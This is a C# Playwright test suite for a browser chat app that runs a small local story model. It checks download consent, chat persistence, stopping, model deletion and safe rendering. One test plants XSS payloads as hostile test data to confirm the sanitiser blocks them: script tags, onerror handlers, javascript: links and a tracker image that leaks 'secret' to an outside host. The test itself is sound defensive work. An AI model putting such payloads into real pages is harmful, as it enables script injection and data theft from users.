using Microsoft.Playwright;

namespace BrainSpawn.Web.Tests;

/// <summary>Real chats with a real model: the 1 MB story toy, downloaded from Hugging Face, which even an emulated graphics chip can run.</summary>
public class ChatTests(Site site) : IClassFixture<Site>
{
    const string Toy = "tinystories:260k";
    static readonly LocatorAssertionsToBeVisibleOptions Slow = new() { Timeout = 90_000 };

    static async Task<AppRig> OpenWithToyAsync(Site site, ColorScheme scheme = ColorScheme.Dark, bool phone = false)
    {
        var app = await AppRig.OpenAsync(site, "", scheme, phone ? 390 : 1280, phone ? 780 : 860, phone);
        await app.Page.Locator("#model").SelectOptionAsync(Toy);
        return app;
    }

    static async Task AskAsync(AppRig app, string text)
    {
        await app.Page.Locator("#composer").FillAsync(text);
        await app.Page.Locator("#composer").PressAsync("Enter");
    }

    [Theory]
    [InlineData(false)]
    [InlineData(true)]
    public async Task A_chat_is_answered_saved_and_there_after_a_reload(bool phone)
    {
        await using var app = await OpenWithToyAsync(site, phone ? ColorScheme.Light : ColorScheme.Dark, phone);
        await app.ShotAsync($"chat-empty-{(phone ? "phone" : "desktop")}");
        var downloads = 0;
        app.Context.Request += (_, r) => { if (r.Url.Contains("stories260K")) downloads++; };
        await AskAsync(app, "Tell me about a dog");
        await Assertions.Expect(app.Page.Locator("#consent")).ToContainTextAsync("Download Story toy (1 MB)?");
        await app.ShotAsync($"chat-consent-{(phone ? "phone" : "desktop")}");
        Assert.Equal(0, downloads); // nothing is fetched before the user agrees
        await app.Page.Locator("#agree").ClickAsync();
        var answer = app.Page.Locator(".message.assistant:not(.writing) .prose");
        await Assertions.Expect(app.Page.Locator("#again")).ToBeVisibleAsync(Slow);
        Assert.True((await answer.InnerTextAsync()).Length > 40, "The answer is almost empty.");
        await Assertions.Expect(app.Page.Locator(".under .note")).ToContainTextAsync("tokens/s");
        await Assertions.Expect(app.Page.Locator("#composer")).ToHaveValueAsync("");
        await app.ShotAsync($"chat-answer-{(phone ? "phone" : "desktop")}");
        var text = await answer.InnerTextAsync();

        await app.Page.ReloadAsync();
        await app.Page.Locator(".shell").WaitForAsync();
        if (phone) await app.Page.Locator(".topbar .only-small").ClickAsync();
        await app.Page.Locator(".chats a", new() { HasText = "Tell me about a dog" }).ClickAsync();
        await Assertions.Expect(app.Page.Locator(".bubble")).ToHaveTextAsync("Tell me about a dog");
        Assert.Equal(text, await answer.InnerTextAsync());
        await app.Page.Locator("#composer").FillAsync("And a cat"); // agreed once, so no second question
        await app.Page.Locator("#send").ClickAsync();
        await Assertions.Expect(app.Page.Locator(".message.assistant:not(.writing) .prose")).ToHaveCountAsync(2, new() { Timeout = 90_000 });
        await Assertions.Expect(app.Page.Locator("#consent")).ToHaveCountAsync(0);
        app.AssertClean();
    }

    [Fact]
    public async Task Stop_ends_an_answer_and_keeps_what_was_written()
    {
        await using var app = await OpenWithToyAsync(site);
        await AskAsync(app, "Tell me a very long story");
        await app.Page.Locator("#agree").ClickAsync();
        await Assertions.Expect(app.Page.Locator(".writing")).ToBeVisibleAsync(Slow);
        await app.Page.Locator("#stop").ClickAsync();
        await Assertions.Expect(app.Page.Locator(".under .note")).ToContainTextAsync("stopped", new() { Timeout = 15_000 });
        await Assertions.Expect(app.Page.Locator("#send")).ToBeVisibleAsync();
        Assert.NotEmpty((await app.Page.Locator(".message.assistant .prose").InnerTextAsync()).Trim());
        app.AssertClean();
    }

    [Fact]
    public async Task A_model_is_listed_as_here_after_use_and_can_be_deleted()
    {
        await using var app = await OpenWithToyAsync(site);
        await AskAsync(app, "Hello");
        await app.Page.Locator("#agree").ClickAsync();
        await Assertions.Expect(app.Page.Locator("#again")).ToBeVisibleAsync(Slow);
        await app.Page.Locator(".sidebar .item[href='#/models']").ClickAsync();
        var row = app.Page.Locator($"[data-model='{Toy}']");
        await Assertions.Expect(row).ToHaveAttributeAsync("data-here", "yes");
        await Assertions.Expect(app.Page.Locator("[data-model='qwen3:4b-q4_k_m']")).ToHaveAttributeAsync("data-here", "no");
        await app.ShotAsync("models");
        await row.GetByRole(AriaRole.Button, new() { Name = "Delete Story toy from this device" }).ClickAsync();
        await Assertions.Expect(row).ToHaveAttributeAsync("data-here", "no");
        await app.Page.ReloadAsync();
        await Assertions.Expect(row).ToBeVisibleAsync(new() { Timeout = 30_000 });
        await Assertions.Expect(row).ToHaveAttributeAsync("data-here", "no");
        app.AssertClean();
    }

    [Fact]
    public async Task What_a_model_writes_cannot_run_or_load_anything()
    {
        await using var app = await AppRig.OpenAsync(site);
        // A saved chat with an answer as bad as a model could be talked into, put where the app keeps its chats.
        await app.Page.EvaluateAsync("""
            async () => {
                const text = '# Title\n\n<script>window.hacked = 1</script><img src=x onerror="window.hacked = 2">\n\n[run](javascript:window.hacked=3) [data](data:text/html,x) [site](https://example.org/a)\n\n![pic](https://tracker.example/p.png?said=secret)\n\n<https://example.org/b> <javascript:window.hacked=4>\n\n| a | b |\n|---|---|\n| 1 | 2 |\n\n```\n<b>code</b>\n```\n\n[ref]\n\n[ref]: javascript:window.hacked=5';
                const chats = await (await navigator.storage.getDirectory()).getDirectoryHandle('chats', { create: true });
                const file = await (await chats.getFileHandle('bad.json', { create: true })).createWritable();
                await file.write(JSON.stringify({ id: 'bad', title: 'Bad answer', updated: '2026-01-01T00:00:00Z', messages: [{ role: 'user', text: '<b>hi</b>' }, { role: 'assistant', text }] }));
                await file.close();
            }
            """);
        var asked = new List<string>();
        app.Context.Request += (_, r) => { if (r.Url.Contains("example")) asked.Add(r.Url); };
        await app.Page.ReloadAsync();
        await app.Page.Locator(".chats a", new() { HasText = "Bad answer" }).ClickAsync();
        var prose = app.Page.Locator(".message.assistant .prose");
        await Assertions.Expect(prose.Locator("h1")).ToHaveTextAsync("Title");
        await Assertions.Expect(prose.Locator("table td")).ToHaveCountAsync(2);
        await Assertions.Expect(prose.Locator("pre code")).ToHaveTextAsync("<b>code</b>\n");
        await Assertions.Expect(app.Page.Locator(".bubble")).ToHaveTextAsync("<b>hi</b>");
        Assert.Equal(0, await prose.Locator("script, img, iframe, b").CountAsync());
        var links = await prose.Locator("a").EvaluateAllAsync<string[]>("all => all.map(a => (a.getAttribute('href') ?? '') + ' ' + a.target)");
        Assert.All(links, l => Assert.Matches("^(https://\\S+ _blank| ?_?b?l?a?n?k?)$", l));
        Assert.Contains("https://example.org/a _blank", links);
        await Task.Delay(500);
        Assert.Empty(asked);
        Assert.True(await app.Page.EvaluateAsync<bool>("window.hacked === undefined"));
        await app.ShotAsync("chat-hostile");
        app.AssertClean();
    }
}
